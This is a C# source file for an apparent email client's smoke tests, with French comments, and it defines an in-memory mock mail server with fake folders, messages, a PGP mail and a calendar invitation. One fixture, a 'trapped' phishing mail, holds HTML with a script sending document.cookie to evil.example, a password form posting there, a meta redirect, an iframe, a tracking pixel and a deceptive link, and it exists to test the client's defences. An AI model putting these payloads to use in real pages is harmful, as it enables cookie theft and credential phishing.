using MimeKit;
using QuaiMail.Core.Accounts;
using QuaiMail.Core.Mail;
using QuaiMail.Core.Reading;

namespace QuaiMail.App.Services;

/// <summary>
/// Serveur de mail du test de fumée : des données de test en mémoire, aucune connexion réseau, jamais de vrai compte.
/// Il accepte un seul mot de passe (<see cref="Password"/>), comme un vrai serveur refuserait les autres.
/// </summary>
internal sealed class SmokeMailService : IMailService
{
    public const string Password = "mot de passe du test de fumée";

    /// <summary>Jeton d'accès accepté pour un compte connecté par le navigateur (fournisseur simulé).</summary>
    public const string AccessToken = "jeton d'accès du test de fumée";

    private static readonly DateTimeOffset Newest = new(2026, 11, 25, 9, 30, 0, TimeSpan.FromHours(1));

    private static readonly MailFolderInfo[] Folders =
    [
        new("INBOX", "INBOX", 0, FolderRole.Inbox, true, 12, 120),
        new("Brouillons", "Brouillons", 0, FolderRole.Drafts, true, 0, 0),
        new("Envoyés", "Envoyés", 0, FolderRole.Sent, true, 0, 3),
        new("Corbeille", "Corbeille", 0, FolderRole.Trash, true, 0, 0),
        new("Archives", "Archives", 0, FolderRole.None, false, 0, 0),
        new("Archives/2026", "2026", 1, FolderRole.None, true, 0, 1),
    ];

    private static readonly string[] Senders = ["Camille Martin", "Service client", "Léa Dubois", "Mairie de Lyon", "Hugo Bernard"];

    private static readonly string[] Subjects =
    [
        "Réunion de jeudi", "Votre facture de novembre", "Photos du week-end", "Inscription à la cantine", "Re: devis cuisine",
    ];

    public Task VerifyAsync(Account account, string password, CancellationToken cancellationToken = default) =>
        password == (account.Auth == AccountAuth.Password ? Password : AccessToken)
            ? Task.CompletedTask
            : Task.FromException(new MailConnectionException(MailError.Authentication, $"{account.Imap.Host}:{account.Imap.Port}", "IMAP"));

    public Task<IReadOnlyList<MailFolderInfo>> GetFoldersAsync(Account account, CancellationToken cancellationToken = default) =>
        Task.FromResult<IReadOnlyList<MailFolderInfo>>([.. _folders]);

    private readonly List<MailFolderInfo> _folders = [.. Folders];

    public async Task<MessagePage> GetMessagesAsync(Account account, string folder, int skip, int take, ReadFilter filter, CancellationToken cancellationToken = default)
    {
        // Un peu de délai, comme un vrai serveur : la barre de chargement apparaît.
        await Task.Delay(150, cancellationToken);
        var total = _folders.FirstOrDefault(f => f.FullName == folder)?.Total ?? 0;
        var all = Enumerable.Range(1, total).Reverse().Select(uid => Header(folder, uid, total)).Where(h => h.Matches(filter)).ToList();
        return new MessagePage(1, all.Count, [.. all.Skip(skip).Take(take)]);
    }

    private static MessageHeader Header(string folder, int uid, int total) =>
        new(
            (uint)uid,
            folder == "Archives/2026" ? "Facture d'électricité" : folder == "INBOX" && uid == TrappedUid ? "Votre facture de novembre" : Subjects[uid % Subjects.Length],
            folder == "INBOX" && uid == TrappedUid ? "Service client" : Senders[uid % Senders.Length],
            $"contact{uid % Senders.Length}@example.org",
            Newest.AddHours((uid - total) * 7),
            uid <= total - 12,
            uid % 17 == 0,
            2048)
        {
            HasAttachments = folder == "INBOX" && uid is (int)TrappedUid or (int)InlineUid,
            MessageId = $"{folder}-{uid}@example.org",

            // Une conversation de trois mails dans la première page.
            Thread = folder == "INBOX" && uid is 112 or 109 ? "INBOX-106@example.org" : string.Empty,
        };

    public Task<IReadOnlyList<MessageDetails>> GetDetailsAsync(Account account, string folder, IReadOnlyList<uint> uids, CancellationToken cancellationToken = default) =>
        Task.FromResult<IReadOnlyList<MessageDetails>>([.. uids.Select(uid => new MessageDetails(uid, $"Bonjour, message de test n° {uid}. Voir la page du site.", folder == "INBOX" && uid is TrappedUid or InlineUid))]);

    public Task<FolderStates> GetStatesAsync(Account account, string folder, IReadOnlyList<uint> uids, CancellationToken cancellationToken = default) =>
        Task.FromResult(new FolderStates(0, []));

    /// <summary>UID du mail piégé de la boîte de réception (le plus récent).</summary>
    public const uint TrappedUid = 120;

    /// <summary>UID d'un mail chiffré (OpenPGP) de la boîte de réception.</summary>
    public const uint EncryptedUid = 118;

    /// <summary>UID d'un mail façon Apple Mail : PDF et photo envoyés « dans le corps ».</summary>
    public const uint InlineUid = 117;

    private static MimeMessage Encrypted() => Raw("""
        From: Hugo Bernard <contact3@example.org>
        To: Camille <camille@example.org>
        Subject: Confidentiel
        MIME-Version: 1.0
        Content-Type: multipart/encrypted; protocol="application/pgp-encrypted"; boundary=ENC

        --ENC
        Content-Type: application/pgp-encrypted

        Version: 1
        --ENC
        Content-Type: application/octet-stream; name="encrypted.asc"
        Content-Disposition: inline; filename="encrypted.asc"

        -----BEGIN PGP MESSAGE-----
        -----END PGP MESSAGE-----
        --ENC--
        """);

    private static MimeMessage Inline() => Raw("""
        From: Léa Dubois <contact2@example.org>
        To: Camille <camille@example.org>
        Subject: Photos du week-end
        MIME-Version: 1.0
        Content-Type: multipart/mixed; boundary=MIX

        --MIX
        Content-Type: text/plain; charset=utf-8

        Voici la photo et le plan.
        --MIX
        Content-Type: application/pdf; name=plan.pdf
        Content-Disposition: inline; filename=plan.pdf
        Content-Transfer-Encoding: base64

        JVBERg==
        --MIX
        Content-Type: image/jpeg; name=IMG_0042.jpeg
        Content-Disposition: inline; filename=IMG_0042.jpeg
        Content-Transfer-Encoding: base64

        /9j/
        --MIX
        Content-Type: text/plain; charset=utf-8

        À bientôt !
        --MIX--
        """);

    /// <summary>UID d'une invitation d'agenda.</summary>
    public const uint InvitationUid = 111;

    private static MimeMessage Invited() => Raw("""
        From: Léa Dubois <contact2@example.org>
        To: Camille <camille@example.org>
        Subject: Invitation
        MIME-Version: 1.0
        Content-Type: multipart/alternative; boundary=ALT

        --ALT
        Content-Type: text/plain; charset=utf-8

        Vous êtes invitée.
        --ALT
        Content-Type: text/calendar; charset=utf-8; method=REQUEST

        BEGIN:VCALENDAR
        PRODID:-//Test//FR
        VERSION:2.0
        METHOD:REQUEST
        BEGIN:VEVENT
        UID:reunion-1@example.org
        SEQUENCE:2
        DTSTAMP:20261201T080000Z
        DTSTART;TZID=Europe/Paris:20261224T140000
        DTEND;TZID=Europe/Paris:20261224T153000
        SUMMARY:Point sur la cuisine
        LOCATION:Salle 2
        ORGANIZER;CN=Léa Dubois:mailto:contact2@example.org
        ATTENDEE;CN=Camille;PARTSTAT=NEEDS-ACTION;RSVP=TRUE:mailto:camille@example.org
        END:VEVENT
        END:VCALENDAR
        --ALT--
        """);

    private static MimeMessage Raw(string text) =>
        MimeMessage.Load(new MemoryStream(System.Text.Encoding.UTF8.GetBytes(text.ReplaceLineEndings("\r\n"))));

    /// <summary>Changements de drapeaux demandés (lu / non lu, étoile).</summary>
    public List<(uint Uid, bool? Seen, bool? Flagged)> FlagChanges { get; } = [];

    /// <summary>Dossier dont le mail est signé en OpenPGP par un correspondant (<see cref="SmokePgp.Correspondent"/>).</summary>
    public const string SignedFolder = "Archives/2026";

    /// <summary>Adresse de l'expéditeur du mail signé (celle que porte la clé du correspondant).</summary>
    public const string SignerAddress = "contact1@example.org";

    /// <summary>Serveur « injoignable » pour les mails complets et l'envoi (relecture hors connexion, boîte d'envoi).</summary>
    public bool Offline { get; set; }

    public Task<MessageContent> GetMessageAsync(Account account, string folder, uint uid, CancellationToken cancellationToken = default)
    {
        if (Offline)
        {
            return Task.FromException<MessageContent>(new MailConnectionException(MailError.ConnectionFailed, $"{account.Imap.Host}:{account.Imap.Port}", "IMAP"));
        }

        var message = uid == TrappedUid && folder == "INBOX" ? Trapped()
            : uid == EncryptedUid && folder == "INBOX" ? Encrypted()
            : uid == InlineUid && folder == "INBOX" ? Inline()
            : uid == InvitationUid && folder == "INBOX" ? Invited()
            : folder == SignedFolder ? SmokePgp.SignedByCorrespondent(Simple(uid))
            : Simple(uid);
        return Task.FromResult(MessageContent.FromMime(uid, message));
    }

    public Task SetFlagsAsync(Account account, string folder, uint uid, bool? seen, bool? flagged, CancellationToken cancellationToken = default) =>
        SetFlagsAsync(account, folder, [uid], seen, flagged, cancellationToken);

    /// <summary>Commandes groupées reçues (sélection de plusieurs mails), une par dossier : « opération dossier nombre ».</summary>
    public List<string> Batches { get; } = [];

    public Task SetFlagsAsync(Account account, string folder, IReadOnlyList<uint> uids, bool? seen, bool? flagged, CancellationToken cancellationToken = default)
    {
        Batches.Add($"flags {folder} {uids.Count}");
        FlagChanges.AddRange(uids.Select(uid => (uid, seen, flagged)));
        return Task.CompletedTask;
    }

    /// <summary>Mails « envoyés » (gardés en mémoire, jamais acheminés : aucun réseau pendant le test de fumée).</summary>
    public List<MimeMessage> Sent { get; } = [];

    public List<ServerCopy> SavedDrafts { get; } = [];

    public List<ServerCopy> DeletedDrafts { get; } = [];

    public Task<SendOutcome> SendAsync(Account account, MimeMessage message, CancellationToken cancellationToken = default)
    {
        if (Offline)
        {
            return Task.FromException<SendOutcome>(new MailConnectionException(MailError.HostNotFound, $"{account.Smtp.Host}:{account.Smtp.Port}", "SMTP"));
        }

        Sent.Add(message);
        return Task.FromResult(new SendOutcome("Envoyés"));
    }

    public Task<ServerCopy?> SaveDraftAsync(Account account, MimeMessage message, ServerCopy? previous, CancellationToken cancellationToken = default)
    {
        if (previous is not null)
        {
            DeletedDrafts.Add(previous);
        }

        var copy = new ServerCopy("Brouillons", (uint)(SavedDrafts.Count + 1));
        SavedDrafts.Add(copy);
        return Task.FromResult<ServerCopy?>(copy);
    }

    public Task DeleteDraftAsync(Account account, ServerCopy copy, CancellationToken cancellationToken = default)
    {
        DeletedDrafts.Add(copy);
        return Task.CompletedTask;
    }

    public List<(uint Uid, string From, string To)> Moves { get; } = [];

    public List<(string Folder, uint Uid)> PermanentlyDeleted { get; } = [];

    /// <summary>Mails marqués « répondu » ou « transféré ».</summary>
    public List<(uint Uid, bool Forwarded)> Answered { get; } = [];

    public Task MarkAnsweredAsync(Account account, string folder, uint uid, bool forwarded, CancellationToken cancellationToken = default)
    {
        Answered.Add((uid, forwarded));
        return Task.CompletedTask;
    }

    /// <summary>Dossiers créés.</summary>
    public List<string> CreatedFolders { get; } = [];

    public Task<string> RenameFolderAsync(Account account, string folder, string name, CancellationToken cancellationToken = default)
    {
        var at = _folders.FindIndex(f => f.FullName == folder);
        var path = folder[..(folder.LastIndexOf('/') + 1)] + name;
        _folders[at] = _folders[at] with { FullName = path, Name = name };
        return Task.FromResult(path);
    }

    public Task<bool> DeleteFolderAsync(Account account, string folder, CancellationToken cancellationToken = default) =>
        Task.FromResult(_folders.RemoveAll(f => f.FullName == folder && f.Total == 0) == 1);

    public async Task<IReadOnlyList<uint>> GetUidsAsync(Account account, string folder, ReadFilter filter, CancellationToken cancellationToken = default) =>
        [.. (await GetMessagesAsync(account, folder, 0, int.MaxValue, filter, cancellationToken)).Messages.Select(m => m.Uid)];

    public Task<string> CreateFolderAsync(Account account, string? parent, string name, CancellationToken cancellationToken = default)
    {
        var path = parent is null ? name : $"{parent}/{name}";
        CreatedFolders.Add(path);
        _folders.Add(new MailFolderInfo(path, name, path.Count(c => c == '/'), FolderRole.None, true, 0, 0));
        return Task.FromResult(path);
    }

    public Task MoveAsync(Account account, string folder, uint uid, string target, CancellationToken cancellationToken = default) =>
        MoveAsync(account, folder, [uid], target, cancellationToken);

    public Task MoveAsync(Account account, string folder, IReadOnlyList<uint> uids, string target, CancellationToken cancellationToken = default)
    {
        Batches.Add($"move {folder} {uids.Count}");
        Moves.AddRange(uids.Select(uid => (uid, folder, target)));
        return Task.CompletedTask;
    }

    public Task<int> MoveBackAsync(Account account, string folder, IReadOnlyList<string> messageIds, string target, CancellationToken cancellationToken = default)
    {
        Batches.Add($"back {folder} {messageIds.Count}");
        return Task.FromResult(messageIds.Count);
    }

    public Task<bool> MoveToTrashAsync(Account account, string folder, uint uid, CancellationToken cancellationToken = default) =>
        MoveToTrashAsync(account, folder, [uid], cancellationToken);

    public Task<bool> MoveToTrashAsync(Account account, string folder, IReadOnlyList<uint> uids, CancellationToken cancellationToken = default)
    {
        if (folder == "Corbeille")
        {
            return Task.FromResult(false);
        }

        Batches.Add($"trash {folder} {uids.Count}");
        Moves.AddRange(uids.Select(uid => (uid, folder, "Corbeille")));
        return Task.FromResult(true);
    }

    public Task DeletePermanentlyAsync(Account account, string folder, uint uid, CancellationToken cancellationToken = default) =>
        DeletePermanentlyAsync(account, folder, [uid], cancellationToken);

    public Task DeletePermanentlyAsync(Account account, string folder, IReadOnlyList<uint> uids, CancellationToken cancellationToken = default)
    {
        Batches.Add($"delete {folder} {uids.Count}");
        PermanentlyDeleted.AddRange(uids.Select(uid => (folder, uid)));
        return Task.CompletedTask;
    }

    public async Task<IReadOnlyList<MessageHeader>> SearchAsync(Account account, string folder, MailSearch search, int limit, CancellationToken cancellationToken = default)
    {
        var page = await GetMessagesAsync(account, folder, 0, 200, ReadFilter.All, cancellationToken);
        return [.. page.Messages
            .Where(m => m.Subject.Contains(search.Text, StringComparison.OrdinalIgnoreCase) || m.FromName.Contains(search.Text, StringComparison.OrdinalIgnoreCase))
            .Where(m => m.FromName.Contains(search.From, StringComparison.OrdinalIgnoreCase) && (!search.WithAttachment || m.HasAttachments))
            .Take(limit)];
    }

    public Task DisconnectAsync(string accountId) => Task.CompletedTask;

    /// <summary>
    /// Mail piégé : script, cadre, formulaire, pixel espion, image d'arrière-plan distante, lien trompeur, plus une
    /// image jointe (cid:), une pièce jointe ordinaire et un exécutable ; refusé par les contrôles DMARC du serveur de
    /// réception (expéditeur usurpé).
    /// </summary>
    private static MimeMessage Trapped()
    {
        var builder = new BodyBuilder
        {
            HtmlBody = """
                <html><head><style>.titre { color: #0f4c81; } body { background: url(https://tracker.example/fond.png) }</style>
                <meta http-equiv="refresh" content="0;url=https://evil.example/"><base href="https://evil.example/"></head>
                <body onload="alert('piège')">
                <h1 class="titre">Votre facture de novembre</h1>
                <p>Bonjour Camille,</p>
                <p><img src="cid:logo@example.org" alt="Logo" width="64" height="64"></p>
                <p>Votre facture est disponible. <a href="https://evil.example/connexion">https://www.banque.example/mon-compte</a></p>
                <script>document.location = 'https://evil.example/vol?c=' + document.cookie;</script>
                <iframe src="https://evil.example/cadre"></iframe>
                <form action="https://evil.example/vol"><input type="password" name="mdp"><button>Se connecter</button></form>
                <img src="https://tracker.example/pixel.gif?id=camille" width="1" height="1">
                <blockquote>Citation d'un ancien message.</blockquote>
                </body></html>
                """,
            TextBody = "Votre facture de novembre.",
        };
        var logo = builder.LinkedResources.Add("logo.png", Logo(), new ContentType("image", "png"));
        logo.ContentId = "logo@example.org";
        builder.Attachments.Add("facture-novembre.pdf", "%PDF-1.7 facture de test"u8.ToArray(), new ContentType("application", "pdf"));
        builder.Attachments.Add("mise-a-jour.exe", "MZ exécutable de test"u8.ToArray(), new ContentType("application", "octet-stream"));
        var message = new MimeMessage(
            [new MailboxAddress("Service client", "contact1@example.org")],
            [new MailboxAddress("Camille", "camille@example.org")],
            "Votre facture de novembre",
            builder.ToMessageBody());
        message.Headers.Add("Authentication-Results", "mx.example.org; spf=fail smtp.mailfrom=evil.example; dkim=none; dmarc=fail (p=REJECT) header.from=example.org");
        return message;
    }

    private static MimeMessage Simple(uint uid) => new(
        [new MailboxAddress(Senders[uid % Senders.Length], $"contact{uid % Senders.Length}@example.org")],
        [new MailboxAddress("Camille", "camille@example.org")],
        Subjects[uid % Subjects.Length],
        new TextPart("plain") { Text = $"Bonjour,\n\nMessage de test n° {uid}.\nVoir https://example.org/page-{uid}\n" });

    /// <summary>Petite image PNG 24×24 (dégradé aux couleurs de Quai), image jointe du mail piégé.</summary>
    private static byte[] Logo() => Convert.FromBase64String("iVBORw0KGgoAAAANSUhEUgAAABgAAAAYCAIAAABvFaqvAAAAJklEQVR4nGPk92lkY2CgHLEwMDNQBYwaNGrQqEGjBo0aNGoQ+QAAsKsCCavxBAIAAAAASUVORK5CYII=");
}

/// <summary>Pas de réseau dans les tests de fumée : l'autoconfiguration n'interroge rien.</summary>
internal sealed class NoNetworkHandler : HttpMessageHandler
{
    protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken cancellationToken) =>
        Task.FromException<HttpResponseMessage>(new HttpRequestException("Pas de réseau pendant le test de fumée."));
}
